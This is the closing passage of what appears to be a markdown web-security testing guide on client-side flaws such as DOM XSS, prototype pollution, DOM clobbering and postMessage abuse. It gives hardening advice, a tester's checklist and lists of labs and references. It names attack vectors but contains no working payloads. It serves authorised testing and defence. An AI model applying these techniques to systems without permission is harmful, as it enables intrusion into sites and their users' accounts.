- **CSP/Trusted Types:** deploy strict nonce/hash-based CSP, `object-src 'none'`, `base-uri 'none'`, `frame-ancestors`; no unsafe-inline/eval; audit JSONP/script gadgets.
- **Security headers:** `Referrer-Policy`, `X-Content-Type-Options`, `Permissions-Policy`, `Cross-Origin-Opener-Policy` (tabnabbing mitigation), `Cross-Origin-Embedder-Policy`/`Resource-Policy` as appropriate.
- **Service workers:** restrict registration scope, serve SW from dedicated headers, audit cache logic, invalidate on logout.

### Testing and monitoring

- Automated tests: unit tests for merge helpers rejecting `__proto__`/`constructor`; E2E tests injecting pollution canaries in URL/hash/postMessage; CSP enforcement tests; sanitizer regression tests.
- Client-side error monitoring/CSP reports for blocked inline scripts; watch for unexpected third-party script loads.
- Dependency scanning and prompt patching for prototype pollution/sanitizer/XSS advisories.
- Periodically test with DOM Invader and manual JS review on high-value flows.

---

## 12. Checklist

- [ ] Enumerated client-side sources and sinks in JS bundles/inline scripts (location, hash, postMessage, storage, referrer → innerHTML, eval, script/link/iframe attrs, jQuery)
- [ ] Tested DOM XSS with canaries per source and confirmed in browser (not just source grep)
- [ ] Tested client-side prototype pollution via query/hash/JSON/form/postMessage (`__proto__`, `constructor.prototype`, dot/bracket paths) and checked `({}).prop` in page context
- [ ] Tested gadgets: script src, HTML/innerHTML, jQuery, framework/library gadgets; DOM Invader scan; callback evidence (`$COLLAB`)
- [ ] Tested DOM clobbering (`id`/`name` collisions) where HTML injection/sanitizer allows; checked sanitizer version/config
- [ ] Tested postMessage listeners (origin validation, sink use) and senders (`targetOrigin: "*"`, sensitive data) with a separate origin you control
- [ ] Tested mXSS/dangling markup/CSTI only in labs; checked CSP/Trusted Types and bypass options ([bypass/02-csp-bypass.md](../bypass/02-csp-bypass.md))
- [ ] Server-side: tested JSON/query merge endpoints for prototype pollution with benign probes on own test account/instance; did not destabilize production or poison other users
- [ ] Minimal proof with own browser/account; redacted; no real-user impact
- [ ] Cleanup: cleared localStorage/state/config changes, removed test payloads, reverted any test data; server restarted if own lab instance polluted
- [ ] Report includes exact source→gadget→sink chain, browser/version, raw requests/evidence, impact, and root-cause fix

---

## 13. Labs and references

- **PortSwigger Web Security Academy** — prototype pollution labs (client-side sources/DOM XSS gadgets; server-side detection and Node gadgets), DOM XSS labs, DOM clobbering, `postMessage` labs, CSP labs, dangling markup/mXSS.
- **PortSwigger Research:**
  - "Prototype pollution" (Olivier Arteau / research) and "Server-Side Prototype Pollution" (2022, Gareth Heyes/PortSwigger) — detection and RCE gadgets.
  - "DOM Clobbering strikes back" / "DOM clobbering" research (Gareth Heyes); "Bypassing CSP" research.
  - "mXSS" / DOMPurify bypass research (Michał Bentkowski and others).
- **PortSwigger Web Security Academy** DOM Invader documentation; **DOMPurify** GitHub/security advisories; **Trusted Types** and CSP spec/docs.
- **OWASP** DOM-based XSS Prevention Cheat Sheet, Prototype Pollution Prevention guidance, WSTG-CLNT; CWE-1321, CWE-79, CWE-94.
- **PayloadsAllTheThings** — Client Side Prototype Pollution, DOM XSS, DOM Clobbering, postMessage, CSS Injection; **HackTricks** — DOM XSS, prototype pollution, postMessage.
- **Node.js security advisories / Snyk** for prototype pollution in libraries; local Node labs for server-side gadget reproduction.
- **Browser URL parsing spec (WHATWG)** for sink/origin parsing edge cases.

**Next:** [20 Race conditions](20-race-conditions.md) · [03 XSS](03-xss.md) · [Bypass: CSP](../bypass/02-csp-bypass.md) · [Chains: XSS → ATO](../chains/02-xss-to-account-takeover.md) · [Payload card: XSS](../payloads/xss.md)
